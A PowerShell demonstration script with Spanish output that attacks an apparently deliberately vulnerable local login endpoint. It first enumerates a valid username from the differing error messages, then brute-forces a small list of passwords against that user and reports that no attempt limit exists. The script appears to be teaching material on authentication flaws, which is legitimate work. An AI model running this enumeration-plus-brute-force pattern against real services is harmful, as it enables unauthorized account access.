[CmdletBinding()]
param(
    [string]$BaseUrl = 'http://localhost:8080'
)

. "$PSScriptRoot/http-demo-helpers.ps1"
Initialize-Utf8Console

Write-Section 'Demo de la versión vulnerable'
Write-Host "Base URL: $BaseUrl" -ForegroundColor Gray

Write-Section '1) Enumeración de usuarios'
Write-Host 'El atacante prueba varios nombres de usuario hasta encontrar uno real.' -ForegroundColor Gray

$candidateUsers = @('usuario_falso', 'admin123', 'test', 'bob', 'alice')
$discoveredUser = $null

foreach ($candidate in $candidateUsers) {
    $result = Invoke-AuthLogin -BaseUrl $BaseUrl -Username $candidate -Password 'cualquiercosa'
    Show-Result -Label "$candidate / cualquiercosa" -Result $result

    if ($result.Body -eq 'Contraseña incorrecta') {
        $discoveredUser = $candidate
        Write-Host "Usuario válido descubierto: $discoveredUser" -ForegroundColor Red
        break
    }
}

if (-not $discoveredUser) {
    $discoveredUser = 'alice'
    Write-Host 'No se detectó un usuario válido en la lista; se usará alice para continuar la demostración.' -ForegroundColor Yellow
}

Write-Host ''
Write-Host 'Interpretación:' -ForegroundColor Green
Write-Host '- Si la respuesta dice "Usuario no existe", el atacante descarta esa cuenta.'
Write-Host '- Si la respuesta dice "Contraseña incorrecta", el atacante confirma que el usuario sí existe.'

Write-Section '2) Fuerza bruta sobre el usuario descubierto'
$passwords = @('123456', 'Password1', 'SpringBoot123!', 'Password123!')

foreach ($password in $passwords) {
    $result = Invoke-AuthLogin -BaseUrl $BaseUrl -Username $discoveredUser -Password $password
    Show-Result -Label "$discoveredUser / $password" -Result $result

    if ($result.StatusCode -eq 200) {
        Write-Host 'Éxito: se encontró la contraseña correcta sin ningún límite de intentos.' -ForegroundColor Red
        break
    }
}

Write-Host ''
Write-Host 'Conclusión:' -ForegroundColor Green
Write-Host 'La versión vulnerable filtra información y permite probar credenciales sin freno.'



